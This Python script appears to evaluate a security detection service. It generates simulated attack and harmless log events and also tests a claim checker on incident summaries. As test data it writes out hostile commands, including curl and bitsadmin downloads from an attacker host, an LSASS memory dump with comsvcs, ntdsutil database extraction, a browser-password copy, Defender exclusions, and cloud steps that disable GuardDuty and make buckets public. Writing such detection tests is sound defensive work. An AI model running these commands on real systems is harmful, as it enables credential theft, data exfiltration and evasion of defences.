"""Phase 4, round 2: new cases written after the round 1 fixes were frozen, and run once.

Different tools, wording and situations from round 1. Names ending in _x have no matching rule.

  python simulator/evaluate_round2.py detect --url URL
  python simulator/evaluate_round2.py claims
"""
import argparse
import json
import os
import random
import sys
from datetime import timedelta

import evaluate_phase4 as r1
from caid_client import DEFAULT_URL, client
from evaluate_phase4 import PS, SYS, Case, run_cases

r1.OUT = os.path.join(r1.HERE, "data", "phase4_round2_results.json")


# ---- Attack steps
def guess_vpn(c):
    for _ in range(c.rng.randint(8, 15)):
        c.login(False, c.evil); c.wait(0.3, 1.2)
    c.login(True, c.evil)
def guess_overnight(c):
    for _ in range(8):
        c.login(False, c.evil); c.wait(16, 28)
    c.login(True, c.evil)
def bought_password_x(c): c.login(True, c.evil)
def word_script(c): c.process(SYS + "wscript.exe", "wscript.exe C:\\Users\\Public\\doc.js", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
def onenote_x(c): c.process(SYS + "cmd.exe", "cmd /c open.cmd", "C:\\Program Files\\Microsoft Office\\root\\Office16\\ONENOTE.EXE")
def temp_program(c): c.process(f"C:\\Users\\{c.user}\\AppData\\Local\\Temp\\setup_{c.n}.exe", "setup.exe", "C:\\Windows\\explorer.exe")
def web_shell_x(c): c.process(SYS + "cmd.exe", "cmd.exe /c ipconfig", SYS + "inetsrv\\w3wp.exe")

def curl_tool(c): c.process(SYS + "curl.exe", f"curl.exe -o C:\\Users\\Public\\t.exe http://{c.evil}/t.exe")
def bits_job(c): c.process(SYS + "bitsadmin.exe", f"bitsadmin /transfer j http://{c.evil}/p.bin C:\\Users\\Public\\p.bin")
def exclusion(c): c.process(PS, "powershell Add-MpPreference -ExclusionPath C:\\Users\\Public")
def wmi_event_x(c): c.sysmon(20, Operation="Created", Destination="C:\\Users\\Public\\p.exe")
def run_key_x(c): c.process(SYS + "reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v U /d C:\\Users\\Public\\p.exe")
def msbuild_x(c): c.process("C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe", "MSBuild.exe C:\\Users\\Public\\p.csproj")

def comsvcs(c): c.process(SYS + "rundll32.exe", "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 640 C:\\p.bin full")
def ntds(c): c.process(SYS + "ntdsutil.exe", "ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\x\" q q")
def dcsync(c): c.security(4662, SubjectUserName=c.user, Properties="{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}")
def roast(c): c.security(4769, TargetUserName=f"{c.user}@CORP.TEST", ServiceName="svc_backup", TicketEncryptionType="0x17")
def browser_passwords_x(c): c.process(PS, f"powershell copy 'C:\\Users\\{c.user}\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data' C:\\Users\\Public")
def token_theft_x(c): c.security(4673, SubjectUserName=c.user, PrivilegeList="SeImpersonatePrivilege")

def remote_ps(c): c.process(SYS + "net.exe", "net group \"domain admins\" /domain", SYS + "wsmprovhost.exe", host=c.server)
def service_push_x(c): c.process(SYS + "sc.exe", f"sc \\\\{c.server} create upd binPath= C:\\Windows\\p.exe")
def rdp_hops(c):
    for i in range(5):
        c.login(True, c.ip, host=f"JMP{c.n}X{i}"); c.wait(2, 9)
def dcom_x(c): c.process(SYS + "cmd.exe", "cmd /c dir \\\\share", SYS + "mmc.exe", host=c.server)

def db_dump(c): c.plain("database", "Select", f"CRM-{c.n}", rows_read=c.rng.randint(15000, 400000))
def ftp_out(c): c.plain("network", "FtpUpload", f"EXT2-{c.n}", bytes_out=c.rng.randint(50_000_000, 2_000_000_000))
def winscp_x(c): c.process("C:\\ProgramData\\WinSCP.com", f"winscp.com /command \"open sftp://x@{c.evil}\" \"put C:\\hr\\*\"")
def trickle_x(c):
    for _ in range(12):
        c.plain("network", "HttpsTraffic", f"EXT3-{c.n}", bytes_out=c.rng.randint(700_000, 900_000)); c.wait(1, 3)

def console_new_ip(c): c.cloud("ConsoleLogin", "signin", additionalEventData={"MFAUsed": "No"}, responseElements={"ConsoleLogin": "Success"})
def leaked_key_x(c): c.cloud("GetCallerIdentity", "sts")
def role_admin(c): c.cloud("AttachRolePolicy", params={"roleName": "app", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"})
def other_password(c): c.cloud("UpdateLoginProfile", params={"userName": "finance.lead"})
def lambda_door_x(c): c.cloud("AddPermission20150331v2", "lambda", params={"principal": "*"})
def config_off(c): c.cloud("StopConfigurationRecorder", "config")
def guard_off(c): c.cloud("DeleteDetector", "guardduty")
def snapshot_db(c): c.cloud("ModifyDBSnapshotAttribute", "rds", params={"attributeName": "restore", "valuesToAdd": ["999"]})
def public_acl(c): c.cloud("PutBucketAcl", "s3", params={"accessControlPolicy": {"grantee": "http://acs.amazonaws.com/groups/global/AllUsers"}})
def miners_x(c): c.cloud("RunInstances", "ec2", params={"instanceType": "p4d.24xlarge", "maxCount": 20})


ON_PREM = [[guess_vpn, guess_overnight, bought_password_x, word_script, onenote_x, temp_program, web_shell_x],
           [curl_tool, bits_job, exclusion, wmi_event_x, run_key_x, msbuild_x],
           [comsvcs, ntds, dcsync, roast, browser_passwords_x, token_theft_x],
           [remote_ps, service_push_x, rdp_hops, dcom_x], [db_dump, ftp_out, winscp_x, trickle_x]]
CLOUD = [[console_new_ip, leaked_key_x, guess_vpn], [role_admin, other_password, lambda_door_x],
         [config_off, guard_off], [snapshot_db, public_acl, miners_x]]


# ---- Harmless situations. "Routine" ones have run on earlier days, as they would in a real company.
def routine(c, days, make):
    """Repeats an action on earlier days and adds it to the person's history."""
    today, logs = c.now, c.logs
    for d in range(1, days + 1):
        c.logs, c.now = [], today - timedelta(days=d)
        c.background_offset = d
        make(c)
        for n, log in enumerate(c.logs):
            log["event_id"] = f"P4-{c.n}-past-{d}-{n}"
        c.background += c.logs
    c.logs, c.now = logs, today
    make(c)

def n_backup(c): routine(c, 6, lambda k: k.plain("network", "BackupTraffic", "VAULT", bytes_out=k.rng.randint(300_000_000, 700_000_000)))
def n_month_report(c): routine(c, 5, lambda k: k.plain("database", "Select", "FINANCE", rows_read=k.rng.randint(12000, 30000)))
def n_first_export(c): c.plain("database", "Select", "SURVEY", rows_read=c.rng.randint(6000, 15000))
def n_video_upload(c): c.plain("network", "HttpsTraffic", "YOUTUBE", bytes_out=c.rng.randint(80_000_000, 400_000_000))
def n_hotel(c):
    c.login(True, c.evil); c.wait(2, 6); c.login(True, c.evil, host="MAIL"); c.wait(2, 9)
    for site in ("CRM", "WIKI", "HR"):
        c.plain("network", "HttpsTraffic", site, c.evil, bytes_out=c.rng.randint(3000, 200_000)); c.wait(2, 9)
def n_new_laptop(c):
    c.ip = f"10.99.{c.n % 250}.9"
    for host in ("MAIL", "FILES", "PRINT"): c.login(True, c.ip, host=host); c.wait(1, 5)
def n_caps_lock(c):
    for _ in range(4): c.login(False, c.ip); c.wait(0.1, 0.5)
    c.login(True, c.ip)
def n_old_phone(c):
    for _ in range(9): c.login(False, c.ip); c.wait(14, 22)
def n_admin_downloads(c): c.process(PS, "powershell Invoke-WebRequest https://download.microsoft.com/dotnet.exe -OutFile C:\\Install\\dotnet.exe")
def n_remote_support(c): c.process(SYS + "ipconfig.exe", "ipconfig /all", SYS + "wsmprovhost.exe")
def n_dev_build(c):
    for _ in range(5): c.process(f"C:\\Users\\{c.user}\\source\\app\\bin\\app.exe", "app.exe --test", "C:\\Program Files\\Microsoft VS Code\\Code.exe"); c.wait(1, 6)
def n_pipeline(c):
    for name in ("PutRolePolicy", "UpdateAssumeRolePolicy", "CreateFunction", "PutBucketPolicy"):
        c.cloud(name, "s3" if "Bucket" in name else "iam", ip=c.ip, params={"policyDocument": "{\"Action\":\"s3:GetObject\",\"Resource\":\"arn:aws:s3:::web/*\"}"}); c.wait(0.2, 1)
def n_helpdesk_reset(c): c.cloud("UpdateLoginProfile", ip=c.ip, params={"userName": "locked.out"})
def n_app_secrets(c):
    for _ in range(5): c.cloud("GetSecretValue", "secretsmanager", ip=c.ip); c.wait(0.5, 3)
def n_offboard(c):
    for name in ("DeleteLoginProfile", "DeleteAccessKey", "DeleteUserPolicy", "DeleteUser"): c.cloud(name, ip=c.ip, params={"userName": "leaver"}); c.wait(0.3, 1)


HARMLESS = [n_backup, n_month_report, n_first_export, n_video_upload, n_hotel, n_new_laptop, n_caps_lock, n_old_phone,
            n_admin_downloads, n_remote_support, n_dev_build, n_pipeline, n_helpdesk_reset, n_app_secrets, n_offboard]


def detect(url, seed):
    rng = random.Random(seed)
    r1.ON_PREM, r1.CLOUD = ON_PREM, CLOUD
    cases = [("attack", *r1.attack(rng, 500 + i, f"2026-08-{5 + i % 20:02d}")) for i in range(30)]
    for i in range(30):
        c = Case(rng, 600 + i, f"2026-08-{5 + i % 20:02d}")
        HARMLESS[i % 15](c)
        cases.append(("harmless", c, HARMLESS[i % 15].__name__))
    with client(url) as http:
        found = run_cases(http, [c for _, c, _ in cases])
    rows = [{"kind": k, "case": name, "incidents": len({h[0] for h in hits}), "severity": sorted({h[1] for h in hits}),
             "why": sorted({h[2] for h in hits})} for (k, _, name), hits in zip(cases, found)]
    for r in rows:
        if (r["kind"] == "attack") != (r["incidents"] == 1):
            print(f"  {r['kind']} {r['incidents']} incidents: {r['case']}  {r['severity']} {r['why'][:4]}")
    a, h = ([r for r in rows if r["kind"] == k] for k in ("attack", "harmless"))
    no_rule = [r for r in a if all(step.endswith("_x") for step in r["case"].replace("  [slow]", "").split(" > "))]
    summary = {"attacks": len(a), "found": sum(r["incidents"] > 0 for r in a), "found_as_one_incident": sum(r["incidents"] == 1 for r in a),
               "attacks_with_no_covered_step": len(no_rule), "of_those_found": sum(r["incidents"] > 0 for r in no_rule),
               "harmless": len(h), "false_alarms": sum(r["incidents"] > 0 for r in h)}
    print(json.dumps(summary))
    r1.save("detection", {"seed": seed, "summary": summary, "cases": rows})


def claims():
    sys.path.insert(0, os.path.join(r1.HERE, "..", "ml-ai-service"))
    from app.falsifiers import recompute_deterministic_risk, run_plain_code_falsifiers
    from app.models import EventMetrics, InvestigateRequest, NormalizedEventInput

    def build(steps):
        events = [NormalizedEventInput(
            event_id=f"EVT-2026-{n}", timestamp=f"2026-08-14T{t}:00Z", source_system=s, raw_actor=who, resolved_entity_id="ENT-EMP-311",
            source_ip=ip, target_asset_id=asset, action=act, outcome="success", kill_chain_stage=st, mitre_technique=m,
            rule_score=0.8, ml_anomaly_score=0.6, metrics=EventMetrics(**x)) for n, (t, s, who, ip, asset, act, st, m, x) in enumerate(steps, 1)]
        req = InvestigateRequest(incident_id="C2", title="t", primary_entity_id="ENT-EMP-311", risk_score=0, severity="HIGH",
                                 blast_radius_hops=1, events=events)
        return req.model_copy(update={"risk_score": recompute_deterministic_risk(req)})

    leak = build([("13:02", "identity", "priya.nair", "77.91.4.18", "VPN-GW", "Logon", "initial_access", "T1078", {}),
                  ("13:20", "endpoint", "CORP\\pnair", "10.4.4.7", "FIN-SRV-3", "Windows 1 cmd.exe", "lateral_movement", "T1021.006", {}),
                  ("13:41", "network", "pnair", "10.4.4.7", "EXT-SITE", "FtpUpload", "exfiltration", "T1048", {"bytes_out": 310_000_000})])
    dump = build([("02:11", "endpoint", "CORP\\omar", "10.8.1.2", "HR-PC-9", "Windows 1 powershell.exe", "execution", "T1059.001", {}),
                  ("02:15", "endpoint", "CORP\\omar", "10.8.1.2", "HR-PC-9", "Windows 1 procdump.exe", "privilege_escalation", "T1003.001", {})])
    true = [
        (leak, "An outsider signed in to the VPN gateway as priya.nair from 77.91.4.18 (EVT-2026-1)."),
        (leak, "About 310 MB was uploaded to an external site."), (leak, "Roughly 0.31 GB left the network at 13:41."),
        (leak, "The intruder then pivoted to the server FIN-SRV-3."), (leak, "The same person appears as CORP\\pnair on the endpoint."),
        (leak, "Company files were sent to an outside address."), (leak, "The activity lasted from 13:02 to 13:41."),
        (leak, "Remote PowerShell (T1021.006) was used."), (leak, "Three events across three systems are linked."),
        (leak, "Block 77.91.4.18 at the firewall."), (dump, "Credentials were dumped with ProcDump."),
        (dump, "PowerShell ran at 02:11, four minutes before the dump."), (dump, "The account CORP\\omar was active on HR-PC-9."),
        (dump, "Nothing shows that information left the company."), (dump, "It is unclear whether other servers were reached."),
        (dump, "If the passwords are reused, customer data could be stolen next."), (dump, "Technique T1003 is confirmed by EVT-2026-2."),
        (dump, "We found no sign of ransomware."), (dump, "The attacker obtained credentials from memory."), (dump, "Reset the password of omar immediately."),
    ]
    false = [
        (leak, "An outsider signed in as daniel.cho."), (leak, "The connection came from 77.91.4.81."), (leak, "About 310 GB was uploaded."),
        (leak, "The upload finished at 15:41."), (leak, "The attacker dumped password hashes from memory."), (leak, "EVT-2026-9 shows a second upload."),
        (leak, "Files on the server were encrypted by ransomware."), (leak, "Technique T1486 was observed."), (leak, "More than 40,000 customer records were read."),
        (leak, "The user CORP\\svc_sql ran the upload."), (dump, "Payroll data was smuggled out to a foreign server."), (dump, "The attacker walked away with the customer list."),
        (dump, "The intruder spread to other machines on the network."), (dump, "310 MB was uploaded."), (dump, "The attack began at 01:05."),
        (dump, "Technique T1048 confirms the theft."), (dump, "The account CORP\\helena was also compromised."), (dump, "Company secrets were leaked online."),
        (dump, "The attacker logged in from 45.9.20.1."), (dump, "The attacker disabled the antivirus first."),
    ]
    rows = []
    for truth, items in ((True, true), (False, false)):
        for req, text in items:
            ids = [req.events[0].event_id]
            audit, _ = run_plain_code_falsifiers(req, {"cited_event_ids": ids}, {"executive_summary": text, "cited_event_ids": ids, "reported_risk_score": req.risk_score})
            rows.append({"true_claim": truth, "claim": text, "rejected": not audit.overall_passed, "problems": [p for c in audit.claims for p in c.problems]})
    summary = {"false_claims_caught": sum(r["rejected"] for r in rows if not r["true_claim"]), "of_false": len(false),
               "true_claims_rejected": sum(r["rejected"] for r in rows if r["true_claim"]), "of_true": len(true)}
    print(json.dumps(summary))
    for r in rows:
        if r["rejected"] == r["true_claim"]:
            print("  WRONG", "true rejected:" if r["true_claim"] else "false missed:", r["claim"], r["problems"])
    r1.save("claims", {"summary": summary, "cases": rows})


if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("step", choices=["detect", "claims"])
    p.add_argument("--url", default=DEFAULT_URL)
    p.add_argument("--seed", type=int, default=909)
    a = p.parse_args()
    detect(a.url, a.seed) if a.step == "detect" else claims()
